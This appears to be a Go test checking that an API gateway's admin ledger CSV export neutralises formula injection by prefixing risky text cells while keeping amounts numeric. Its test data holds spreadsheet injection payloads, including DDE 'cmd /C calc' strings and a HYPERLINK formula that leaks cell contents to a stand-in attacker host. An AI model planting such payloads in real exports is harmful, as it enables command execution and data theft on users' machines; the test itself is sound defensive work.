package gateway_test

import (
	"encoding/csv"
	"fmt"
	"net/http"
	"strings"
	"testing"
)

// TestLedgerCSVInjection: values a client or an admin chooses reach GET /v1/admin/ledger.csv. A
// text cell starting with =, +, -, @, a tab or a carriage return gets a ' before it; amounts and
// counts stay numbers.
func TestLedgerCSVInjection(t *testing.T) {
	e := setup(t)
	users := []string{"=1+cmd|' /C calc'!A0", "@SUM(1+9)*cmd|' /C calc'!A0", "+plus", "-minus"}
	for i, u := range users {
		e.mustAdmin("POST", "/v1/admin/users", map[string]any{"id": u, "plan": "pro"}, 201)
		rid := fmt.Sprintf(`=HYPERLINK("http://attacker.invalid/?leak="&C2&D2,"open")%d`, i)
		r := e.do("POST", "/v1/chat/completions", chatBody("cheap", "csv", map[string]any{"user": u}),
			map[string]string{"Authorization": "Bearer " + appKey, "X-Request-Id": rid, "X-Label-Team": "@team"})
		if r.Status != 200 {
			t.Fatalf("user %q: %d %s", u, r.Status, r.Raw)
		}
	}
	// A negative amount (as a refund row would carry): it stays -1.5, a number.
	if _, err := e.st.DB.Exec(`UPDATE ledger SET charge_num = '-3', charge_den = '2' WHERE user_id = '-minus'`); err != nil {
		t.Fatal(err)
	}
	req, _ := http.NewRequest("GET", e.gw.URL+"/v1/admin/ledger.csv", nil)
	req.Header.Set("Authorization", "Bearer "+adminToken)
	cr, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	rows, err := csv.NewReader(cr.Body).ReadAll()
	cr.Body.Close()
	if err != nil || len(rows) < 5 {
		t.Fatalf("csv: %v, %d rows", err, len(rows))
	}
	head := rows[0]
	col := map[string]int{}
	for i, h := range head {
		col[h] = i
	}
	numeric := map[string]bool{"time": true, "input_tokens": true, "cache_read": true, "cache_write": true, "output_tokens": true,
		"reasoning_tokens": true, "cost_usd": true, "cost_num": true, "cost_den": true, "charge": true, "charge_num": true,
		"charge_den": true, "stream": true}
	found, negative := 0, false
	for _, row := range rows[1:] {
		for i, c := range row {
			if numeric[head[i]] || c == "" {
				continue
			}
			if strings.ContainsRune("=+-@\t\r", rune(c[0])) {
				t.Fatalf("column %s: cell %q starts with a formula character", head[i], c)
			}
		}
		u := row[col["user"]]
		for _, w := range users {
			if u == "'"+w {
				found++
				if !strings.HasPrefix(row[col["client_request_id"]], `'=HYPERLINK(`) || !strings.Contains(row[col["labels"]], "@team") {
					t.Fatalf("row of %q: client_request_id %q labels %q", w, row[col["client_request_id"]], row[col["labels"]])
				}
				if w == "-minus" {
					negative = true
					if row[col["charge"]] != "-1.5" || row[col["charge_num"]] != "-3" || row[col["charge_den"]] != "2" {
						t.Fatalf("negative amount: charge %q num %q den %q", row[col["charge"]], row[col["charge_num"]], row[col["charge_den"]])
					}
				}
			}
		}
	}
	if found != len(users) || !negative {
		t.Fatalf("%d of %d payload rows found", found, len(users))
	}
	t.Logf("PASS ledger.csv: user ids =, @, +, - and X-Request-Id =HYPERLINK(...) written with a ' prefix; no text cell starts with = + - @ TAB CR; a negative charge stays -1.5 (-3/2) (%d rows)", len(rows)-1)
}
